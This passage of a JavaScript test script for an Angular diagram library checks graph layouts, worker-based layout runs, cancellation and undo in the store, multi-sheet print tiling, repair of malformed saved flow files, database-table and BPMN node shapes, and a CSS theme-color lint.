  const makeGraph = (count, cycles = 0) => ({
    nodes: Array.from({ length: count }, (_, i) => ({ id: 'n' + i, position: { x: 0, y: 0 }, width: 80 + Math.round(random() * 140), height: 40 + Math.round(random() * 60) })),
    edges: Array.from({ length: count - 1 + cycles }, (_, i) =>
      i < count - 1
        ? { id: 'e' + i, source: 'n' + Math.floor(random() * (i + 1)), target: 'n' + (i + 1) }
        : { id: 'c' + i, source: 'n' + Math.floor(random() * count), target: 'n' + Math.floor(random() * count) }),
  });
  const getOverlaps = ({ nodes }, positions) => {
    const rects = nodes.map((n) => ({ ...positions.get(n.id), width: n.width - 0.6, height: n.height - 0.6 }));
    let found = 0;
    for (let i = 0; i < rects.length; i++) for (let j = i + 1; j < rects.length; j++) if (core.rectsIntersect(rects[i], rects[j])) found++;
    return found;
  };
  assert.deepEqual(layouts.N_FLOW_LAYOUTS.map(({ id }) => id), ['layered', 'tree', 'mind-map', 'radial', 'force', 'grid', 'timeline']);
  for (const graph of [makeGraph(1), makeGraph(2), makeGraph(60), makeGraph(60, 20), makeGraph(400, 50)]) {
    for (const { id, layout } of layouts.N_FLOW_LAYOUTS) {
      const { positions } = await layout(graph, {}, signal);
      assert.equal(positions.size, graph.nodes.length, id);
      assert.ok([...positions.values()].every(({ x, y }) => Number.isFinite(x + y)), id);
      assert.equal(getOverlaps(graph, positions), 0, id + ' puts a node over another one');
      // The same graph gives the same drawing.
      assert.deepEqual((await layout(graph, {}, signal)).positions, positions, id);
    }
  }
  // A long chain does not run out of stack, and the quick layouts are quick.
  const chain = { nodes: makeGraph(5000).nodes, edges: Array.from({ length: 4999 }, (_, i) => ({ id: 'e' + i, source: 'n' + i, target: 'n' + (i + 1) })) };
  for (const { id, layout } of layouts.N_FLOW_LAYOUTS.filter((choice) => choice.id !== 'force')) {
    const from = performance.now();
    await layout(chain, {}, signal);
    assert.ok(performance.now() - from < 2500, id + ' is slow with 5000 nodes');
  }

  const box = (id, extra = {}) => ({ id, position: { x: 0, y: 0 }, width: 100, height: 40, ...extra });
  const wire = (source, target) => ({ id: source + target, source, target });
  const family = { nodes: ['r', 'a', 'b', 'c'].map((id) => box(id)), edges: [wire('r', 'a'), wire('r', 'b'), wire('a', 'c')] };
  const tree = layouts.treeLayout(family, { nodeSep: 20, rankSep: 50 }, signal);
  assert.deepEqual([...tree.positions].sort().map(([id, p]) => [id, p.x - tree.positions.get('r').x, p.y]), [['a', -60, 90], ['b', 60, 90], ['c', -60, 180], ['r', 0, 0]]);
  assert.deepEqual(tree.sides, { source: 'bottom', target: 'top' });
  const map = layouts.mindMapLayout(family, {}, signal);
  const sideOf = (id) => Math.sign(map.positions.get(id).x - map.positions.get('r').x);
  assert.deepEqual([sideOf('a'), sideOf('c'), sideOf('b'), map.floating], [1, 1, -1, 'horizontal']);
  const grid = layouts.gridLayout(family, { columns: 3, nodeSep: 10 }, signal).positions;
  assert.deepEqual([...grid.values()], [{ x: 0, y: 0 }, { x: 110, y: 0 }, { x: 220, y: 0 }, { x: 0, y: 50 }]);
  const dated = { nodes: [box('late', { data: { on: '2027-03-01' } }), box('none'), box('soon', { data: { on: new Date('2027-01-01') } })], edges: [] };
  const line = layouts.timelineLayout(dated, { timeKey: 'on' }, signal).positions;
  assert.deepEqual([...line.keys()], ['soon', 'late', 'none']);
  assert.ok(line.get('soon').y < 0 && line.get('late').y > 0);

  // In a worker
  const listeners = [];
  let worker;
  let stopped = 0;
  class FakeWorker {
    postMessage(data) { queueMicrotask(() => listeners.forEach((run) => run({ data: structuredClone(data) }))); }
    terminate() { stopped++; this.ended = true; }
  }
  const { addEventListener: oldListen, postMessage: oldPost } = globalThis;
  globalThis.addEventListener = (_, run) => listeners.push(run);
  globalThis.postMessage = (data) => !worker.ended && worker.onmessage({ data: structuredClone(data) });
  layouts.runLayoutWorker();
  const create = () => (worker = new FakeWorker());
  const withFunctions = { ...dated, nodes: dated.nodes.map((n) => ({ ...n, data: { ...n.data, run: () => 1 } })) };
  const far = await layouts.createWorkerLayout('timeline', create)(withFunctions, { timeKey: 'on' }, signal);
  assert.deepEqual(far.positions, line);
  await assert.rejects(layouts.createWorkerLayout('nope', create)(family, {}, signal), /does not have the layout "nope"/);
  const stop = new AbortController();
  const waiting = layouts.createWorkerLayout('force', create)(family, {}, stop.signal);
  stop.abort();
  await assert.rejects(waiting, { name: 'AbortError' });
  assert.equal(stopped, 3, 'Each worker stops at the end');
  // The one that was cancelled can still answer, because this worker does not really stop.
  Object.assign(globalThis, { addEventListener: oldListen, postMessage: oldPost ?? (() => {}) });

  // In the store
  const injector = createEnvironmentInjector([flow.NFlowStore], null);
  const store = injector.get(flow.NFlowStore);
  const node = (id, x, y, extra = {}) => ({ id, position: { x, y }, width: 100, height: 40, data: { label: id }, ...extra });
  const start = () => {
    store.setNodes([
      node('g', 0, 0, { type: 'group', width: 200, height: 100 }),
      node('a', 10, 50, { parentId: 'g' }), node('b', 10, 50, { parentId: 'g' }), node('c', 10, 50, { parentId: 'g' }),
      node('x', 5, 5), node('y', 9, 9),
    ]);
    store.setEdges([
      { ...wire('a', 'b'), waypoints: [{ x: 1, y: 1 }] }, wire('a', 'c'),
      { ...wire('x', 'b'), waypoints: [{ x: 1, y: 1 }] }, wire('x', 'y'),
    ]);
  };
  const of = (id) => store.nodesById().get(id);
  const edge = (id) => store.edges().find((e) => e.id === id);
  start();
  // What is inside a group goes with it, and its connections count as the ones of the group.
  assert.equal(await store.autoLayout({ layout: layouts.treeLayout }), true);
  assert.deepEqual(of('a').position, { x: 10, y: 50 });
  assert.equal(of('g').position.y, of('y').position.y);
  assert.ok(of('x').position.y < of('g').position.y);
  assert.deepEqual([edge('xb').waypoints, edge('ab').waypoints], [undefined, [{ x: 1, y: 1 }]]);
  assert.deepEqual([of('x').sourcePosition, of('a').sourcePosition], ['bottom', undefined]);
  store.undo();
  assert.deepEqual([of('x').position, edge('xb').waypoints], [{ x: 5, y: 5 }, [{ x: 1, y: 1 }]]);

  // Only inside the group, which gets the size of its content
  assert.equal(await store.autoLayout({ layout: layouts.mindMapLayout, groupId: 'g' }), true);
  assert.deepEqual([of('g').position, of('x').position], [{ x: 0, y: 0 }, { x: 5, y: 5 }]);
  const inside = ['a', 'b', 'c'].map((id) => of(id).position);
  assert.deepEqual([Math.min(...inside.map((p) => p.x)), Math.min(...inside.map((p) => p.y))], [24, 56]);
  assert.deepEqual([of('g').width, of('g').height], [Math.max(...inside.map((p) => p.x)) + 124, Math.max(...inside.map((p) => p.y)) + 64]);
  assert.deepEqual([edge('ab').floating, edge('xy').floating], ['horizontal', undefined]);
  await store.autoLayout({ groupId: 'g' });
  assert.equal(edge('ab').floating, undefined, 'Another layout takes the connections back to their handles');
  assert.equal(await store.autoLayout({ groupId: 'x' }), false);

  // A pinned node stays, and the others go around it.
  start();
  store.setNodes(store.nodes().map((n) => (n.id === 'x' ? { ...n, pinned: true, position: { x: 700, y: 300 } } : n)));
  for (const { layout } of layouts.N_FLOW_LAYOUTS) {
    await store.autoLayout({ layout });
    assert.deepEqual(of('x').position, { x: 700, y: 300 });
  }

  // It can be cancelled, and another one takes its place.
  const slow = (_, __, signal) => new Promise((_, reject) => signal.addEventListener('abort', () => reject(signal.reason)));
  const before = store.nodes();
  const first = store.autoLayout({ layout: slow });
  assert.equal(store.isArranging(), true);
  const second = store.autoLayout({ layout: () => new Promise(() => {}) });
  assert.equal(await first, false);
  assert.equal(store.isArranging(), true);
  assert.equal(store.cancelLayout(), true);
  assert.equal(await second, false);
  assert.deepEqual([store.isArranging(), store.cancelLayout(), store.nodes() === before], [false, false, true]);
  await assert.rejects(store.autoLayout({ layout: () => Promise.reject(new Error('broken')) }), /broken/);
  assert.deepEqual([store.isArranging(), store.nodes() === before], [false, true]);

  store.setLayouts([...layouts.N_FLOW_LAYOUTS, { id: 'mine', label: 'Mine', layout: layouts.gridLayout, options: { columns: 1 } }]);
  assert.deepEqual(store.commands().filter((c) => c.submenu === 'Layout').map((c) => c.label), ['By levels', 'Tree', 'Mind map', 'Radial', 'By connections', 'Grid', 'Timeline', 'Mine']);
  injector.destroy();

  // A floating edge leaves by the side that looks at the other node.
  const at = (x, y) => ({ x, y, width: 100, height: 40 });
  assert.deepEqual([at(300, 0), at(-300, 0), at(0, 200), at(0, -200)].map((other) => core.getFacingSide(at(0, 0), other)), ['right', 'left', 'bottom', 'top']);
  assert.equal(core.getFacingSide(at(0, 0), at(20, 300), 'horizontal'), 'right');
  const svg = core.exportFlowToSvg([node('p', 300, 0), node('q', 0, 0)], [{ ...wire('p', 'q'), type: 'straight', floating: true }]);
  assert.match(svg, /d="M ?300[ ,]20 ?L ?100[ ,]20/);
}

// v0.15.0: paper, and the saved format
{
  const near = (a, b, message) => assert.ok(Math.abs(a - b) < 0.01, `${message}: ${a} is not ${b}`);
  const big = { x: -50, y: 20, width: 3000, height: 1500 };
  const four = core.getPrintLayout(big, { sheets: 4 });
  assert.ok(four.columns * four.rows <= 4);
  for (const options of [{ sheets: 4 }, { sheets: 1 }, { sheets: { columns: 2, rows: 2 } }, { sheets: 7, paper: 'letter', orientation: 'portrait' }, { scale: 1 }, { scale: 0.4, paper: 'a3', margin: 0, overlap: 0 }]) {
    const { sheets, columns, rows, scale, paper, margin } = core.getPrintLayout(big, options);
    const name = JSON.stringify(options);
    assert.equal(sheets.length, columns * rows, name);
    const first = sheets[0].area;
    const last = sheets.at(-1).area;
    assert.ok(first.x <= big.x + 0.01 && first.y <= big.y + 0.01, name);
    assert.ok(last.x + last.width >= big.x + big.width - 0.01 && last.y + last.height >= big.y + big.height - 0.01, name);
    near(first.width * scale, paper.width - margin * 2, name);
    near(first.height * scale, paper.height - margin * 2, name);
    // Two sheets share a part, to put them together.
    if (columns > 1) near((first.x + first.width - sheets[1].area.x) * scale, ((options.overlap ?? 5) * 96) / 25.4, name);
  }
  assert.ok(four.scale > core.getPrintLayout(big, { sheets: 1 }).scale);
  assert.equal(core.getPrintLayout({ x: 0, y: 0, width: 100, height: 100 }).scale, 1, 'A small graph is not larger');
  const landscape = core.getPrintLayout(big).paper;
  assert.ok(landscape.width > landscape.height);
  assert.ok(core.getPrintLayout(big, { scale: 1000 }).sheets.length <= 400);
  for (const area of [{ x: 0, y: 0, width: 0, height: 0 }, { x: 0, y: 0, width: 1e6, height: 1 }]) {
    assert.ok(Number.isFinite(core.getPrintLayout(area, { sheets: 4, margin: 500, overlap: 500 }).scale));
  }

  const a = { id: 'a', position: { x: 0, y: 0 }, data: { any: [1, null] } };
  const b = { id: 'b', position: { x: 9, y: 9 }, data: {} };
  const codes = (saved, options) => core.parseFlow(saved, options).issues.map(({ code, path }) => `${code} ${path}`);
  assert.deepEqual(codes({ nodes: [a, b], edges: [{ id: 'e', source: 'a', target: 'b', sourceHandle: null }] }), []);
  assert.deepEqual(core.parseFlow(JSON.stringify({ nodes: [a], edges: [] })).flow, { version: 1, nodes: [a], edges: [] });
  assert.deepEqual(codes('{'), ['json ']);
  assert.deepEqual(codes([]), ['value ']);
  assert.deepEqual(codes(null), ['value ']);
  assert.deepEqual(codes({}), ['value nodes', 'value edges']);
  assert.deepEqual(codes({ version: 2, nodes: [], edges: [] }, { repair: true }), ['version version']);
  const broken = {
    version: 1,
    nodes: [
      a, { ...b, width: '100', zIndex: null }, { ...a }, { id: 'c', position: { x: 'left' }, data: {} }, { id: 'd', position: { x: 0, y: 0 } },
      { ...a, id: 'p', parentId: 'q' }, { ...a, id: 'q', parentId: 'p' }, { ...a, id: 'r', parentId: 'nobody' }, 7,
    ],
    edges: [
      { id: 'ok', source: 'a', target: 'b', strokeDash: [4, -1], waypoints: [{ x: 1, y: 2 }] },
      { id: 'no', source: 'a', target: 'c' }, { id: 'half', source: 'a' },
    ],
    layers: [{ id: 'l', label: 'L' }, { id: 'm' }],
    viewport: { x: 0, y: 0, zoom: 0 },
  };
  assert.equal(core.parseFlow(broken).flow, null);
  const fixed = core.parseFlow(broken, { repair: true });
  assert.deepEqual(fixed.issues.map(({ code, path }) => `${code} ${path}`), [
    'duplicate nodes[2].id', 'value nodes[3].position', 'value nodes[4].data', 'value nodes[8]', 'value nodes[1].width',
    'cycle nodes[5].parentId', 'missing-node nodes[7].parentId', 'value edges[0].strokeDash', 'missing-node edges[1].target', 'value edges[2].target',
    'value layers[1].label', 'value viewport',
  ].sort((x, y) => fixed.issues.findIndex((i) => x.endsWith(' ' + i.path)) - fixed.issues.findIndex((i) => y.endsWith(' ' + i.path))));
  assert.deepEqual(fixed.flow.nodes.map(({ id }) => id), ['a', 'b', 'p', 'q', 'r']);
  assert.deepEqual(fixed.flow.edges, [{ id: 'ok', source: 'a', target: 'b', waypoints: [{ x: 1, y: 2 }] }]);
  assert.deepEqual(codes(fixed.flow), [], 'What it repairs is right');

  // In the store
  const injector = createEnvironmentInjector([flow.NFlowStore], null);
  const store = injector.get(flow.NFlowStore);
  store.setNodes([{ id: 'g', type: 'group', width: 400, height: 300, position: { x: 0, y: 0 }, data: {} }, { ...a, parentId: 'g' }, b]);
  store.setEdges([{ id: 'e', source: 'a', target: 'b' }]);
  store.toggleGroupCollapse('g');
  const saved = JSON.stringify(store.toObject());
  assert.equal(JSON.parse(saved).version, core.N_FLOW_FORMAT_VERSION);
  const before = store.nodes();
  assert.equal(store.load('{"nodes":[]}').flow, null);
  assert.equal(store.nodes(), before, 'Nothing changes if it is wrong');
  assert.equal(store.canUndo(), true);
  store.load({ nodes: [b], edges: [] });
  assert.deepEqual(store.nodes().map(({ id }) => id), ['b']);
  store.undo();
  assert.deepEqual([store.nodes().length, store.edges().length], [3, 1]);

  // A group that was saved closed opens with its own size.
  const other = createEnvironmentInjector([flow.NFlowStore], null);
  const reopened = other.get(flow.NFlowStore);
  assert.deepEqual(reopened.load(saved).issues, []);
  reopened.toggleGroupCollapse('g');
  const group = reopened.nodesById().get('g');
  assert.deepEqual([group.width, group.height, group.expandedSize], [400, 300, undefined]);
  await assert.rejects(store.drawForExport(() => null), /on a page/);
  injector.destroy();
  other.destroy();

  // The entry loads on a server, and only works on a page.
  const exporting = await import(pathToFileURL(resolve('packages/flow/dist/fesm2022/neuralangular-angular-flow-export.mjs')).href);
  assert.deepEqual(Object.keys(exporting).sort(), ['NFlowExportComponent', 'exportFlowImage', 'printFlow', 'saveFlowFile']);
}

// v0.16.0: tables, classes and BPMN
{
  const { parseRecordField: parse, formatRecordField: format } = core;
  for (const text of ['id', 'id: uuid', '+ save(file: File): boolean', '- run()', '# a: Map<string, number>', '~ x(a: (b) => c): void']) {
    assert.equal(format({ id: '1', ...parse(text) }), text);
  }
  assert.equal(format({ id: '1', ...parse('  +save( a ) :  int ') }), '+ save(a): int');
  for (const text of ['', '  ', '+', ': text']) assert.equal(parse(text), null, text);
  const cleared = { id: '1', name: 'a', type: 'int', visibility: 'public', ...parse('b') };
  assert.deepEqual([cleared.name, cleared.type, cleared.visibility], ['b', undefined, undefined]);

  const table = (id, x, y, fields, rest) => ({ id, type: 'entity', position: { x, y }, data: { title: id }, record: { fields, ...rest } });
  const one = table('one', 0, 0, [{ id: 'id', name: 'id', type: 'uuid', key: 'primary' }, { id: 'name', name: 'name', type: 'text', optional: true }]);
  const two = table('two', 500, 300, [{ id: 'id', name: 'id', key: 'primary' }, { id: 'one', name: 'one_id', type: 'uuid', key: 'foreign' }]);
  const layout = core.getRecordLayout(one);
  assert.equal(layout.height, core.RECORD_HEADER_SIZE + 2 * core.RECORD_ROW_SIZE);
  assert.deepEqual(core.getNodeDimensions(one, new Map([['one', { width: 1, height: 1 }]])), { width: layout.width, height: layout.height });
  assert.equal(core.getRecordLayout({ ...one, width: 300 }).width, 300);
  assert.ok(core.getRecordLayout({ ...one, data: { title: 'A very long name for a table' } }).width > layout.width);
  const klass = core.getRecordLayout({ record: { fields: [], methods: [], stereotype: 'interface' } });
  assert.ok(klass.height > klass.header && klass.lines.length === 2);

  // Changes
  const edge = { id: 'e', source: 'one', sourceHandle: 'id', target: 'two', targetHandle: 'one' };
  const change = (c, nodes = [one, two]) => core.changeRecord(nodes, [edge], 'two', c);
  const names = (result) => result.nodes[1].record.fields.map(({ id }) => id);
  assert.deepEqual(names(change({ type: 'add', section: 'fields', after: 'id', field: { id: 'x', name: 'x' } })), ['id', 'x', 'one']);
  assert.deepEqual(names(change({ type: 'move', id: 'one', by: -1 })), ['one', 'id']);
  const removed = change({ type: 'remove', id: 'one' });
  assert.deepEqual([names(removed), removed.edges], [['id'], []]);
  assert.equal(change({ type: 'remove', id: 'id' }).edges.length, 1, 'An edge with the same id in the other table stays');
  const same = [one, two];
  for (const c of [{ type: 'move', id: 'id', by: -1 }, { type: 'remove', id: 'no' }, { type: 'add', section: 'fields', field: { id: 'id', name: 'x' } }, { type: 'update', id: 'id', changes: { name: 'id' } }]) {
    assert.equal(change(c, same).nodes, same, JSON.stringify(c));
  }

  // The edges go from row to row, at the side that looks at the other table, without the DOM.
  const injector = createEnvironmentInjector([flow.NFlowStore], null);
  const store = injector.get(flow.NFlowStore);
  store.setNodes([one, two]);
  store.setEdges([edge]);
  const ends = () => {
    const [{ sourceX, sourceY, targetX, targetY }] = store.resolvedEdges();
    return [sourceX, sourceY, targetX, targetY];
  };
  const y = (row) => core.RECORD_HEADER_SIZE + (row + 0.5) * core.RECORD_ROW_SIZE;
  assert.deepEqual(ends(), [layout.width, y(0), 500, 300 + y(1)]);
  store.updateNodes(['two'], () => ({ position: { x: -500, y: 0 } }));
  assert.deepEqual(ends(), [0, y(0), -500 + core.getRecordLayout(two).width, y(1)]);
  store.changeRecord('two', { type: 'move', id: 'one', by: -1 });
  assert.equal(ends()[3], y(0), 'The edge follows its field');
  store.changeRecord('two', { type: 'remove', id: 'one' });
  assert.equal(store.edges().length, 0);
  store.undo();
  assert.deepEqual([store.edges().length, store.nodesById().get('two').record.fields.length], [1, 2]);
  store.setEdges([{ ...edge, target: 'one', targetHandle: 'name' }]);
  assert.deepEqual(ends(), [layout.width, y(0), layout.width, y(1)], 'A table that points to itself');
  assert.match(core.exportFlowToSvg([one, two], [edge]), /PK[\s\S]*one_id/);
  assert.equal(core.searchFlow([one, two], [], 'one_id')[0].id, 'two');
  assert.deepEqual(core.diffWorkflowGraphs({ nodes: [one], edges: [] }, { nodes: [{ ...one, record: { fields: [] } }], edges: [] }).nodes.one.changedFields, ['record']);
  injector.destroy();

  // Saved
  const issues = (record) => core.parseFlow({ nodes: [{ ...one, record }], edges: [] }).issues.map(({ path }) => path);
  assert.deepEqual(issues(one.record), []);
  for (const record of [{}, { fields: [{ id: 'a' }] }, { fields: [{ id: 'a', name: 'a', key: 'x' }] }, { fields: [{ id: 'a', name: 'a' }], methods: [{ id: 'a', name: 'b' }] }]) {
    assert.deepEqual(issues(record), ['nodes[0].record'], JSON.stringify(record));
  }

  const notations = await import(pathToFileURL(resolve('packages/flow/dist/fesm2022/neuralangular-angular-flow-notations.mjs')).href);
  assert.deepEqual(Object.keys(notations).sort(), ['NFlowRecordNodeComponent', 'N_FLOW_BPMN_SHAPES', 'N_FLOW_BPMN_SHAPES_ES', 'N_FLOW_RECORD_TYPES', 'N_FLOW_RELATIONS']);
  assert.equal(new Set(notations.N_FLOW_BPMN_SHAPES.map((s) => s.name)).size, 22);
  for (const shape of [...notations.N_FLOW_BPMN_SHAPES, ...notations.N_FLOW_BPMN_SHAPES_ES]) {
    assert.ok(shape.label, shape.name);
    for (const size of [shape.size, { width: 400, height: 90 }, { width: 10, height: 10 }]) {
      const node = { id: 'n', type: 'shape', position: { x: 0, y: 0 }, data: {}, appearance: { shape: shape.name } };
      const look = core.getShapeGeometry(node, size, notations.N_FLOW_BPMN_SHAPES);
      assert.equal(look.shape, shape.name);
      assert.doesNotMatch(look.path + look.details, /NaN|undefined|Infinity/, shape.name);
      assert.ok(look.anchors.every((p) => p.x >= -0.01 && p.x <= size.width + 0.01 && p.y >= -0.01 && p.y <= size.height + 0.01), shape.name);
    }
  }
  for (const relation of Object.values(notations.N_FLOW_RELATIONS)) {
    for (const marker of [relation.markerStart, relation.markerEnd]) {
      if (marker !== 'none') assert.equal(core.resolveMarker(marker, '#000').type, marker);
    }
  }
}

// The accents and the neutral colors come from the theme. A fixed color is fine as the fallback of a
// variable, and for the types of the ports.
const fixedAccents = readFileSync('packages/flow/src/styles/neural-flow.css', 'utf8')
  .split('\n')
  .filter((line, index, lines) => !lines[index - 1]?.includes('data-port-type'))
  .filter((line) =>
    /rgba\((66, 133, 244|102, 157, 246|138, 180, 248|123, 92, 246|255, 255, 255|15, 23, 42)|#(4285f4|669df6|8ab4f8|7b5cf6|9d7bff|1a1a2e)/i.test(
      line.replace(/var\(--.*/, ''),
    ),
  );
assert.deepEqual(fixedAccents, [], 'Use a --nf-* token, such as --nf-primary or --nf-ink, instead of a fixed color');

console.log('Neural Flow v0.8.0 package tests passed (Executable Code Nodes, Fixture Tests, Sandbox Timeout/Memory/Network Limits, Pin & Reuse in Flow B, Triggers & CRM Dedup, Shapes, Reusable Subflows, Wire Insert, Heal Delete, Pinned Rearrange, Quick-Add, Collab, Export, A11y, Replay, Diff, 5k-node Quadtree).');
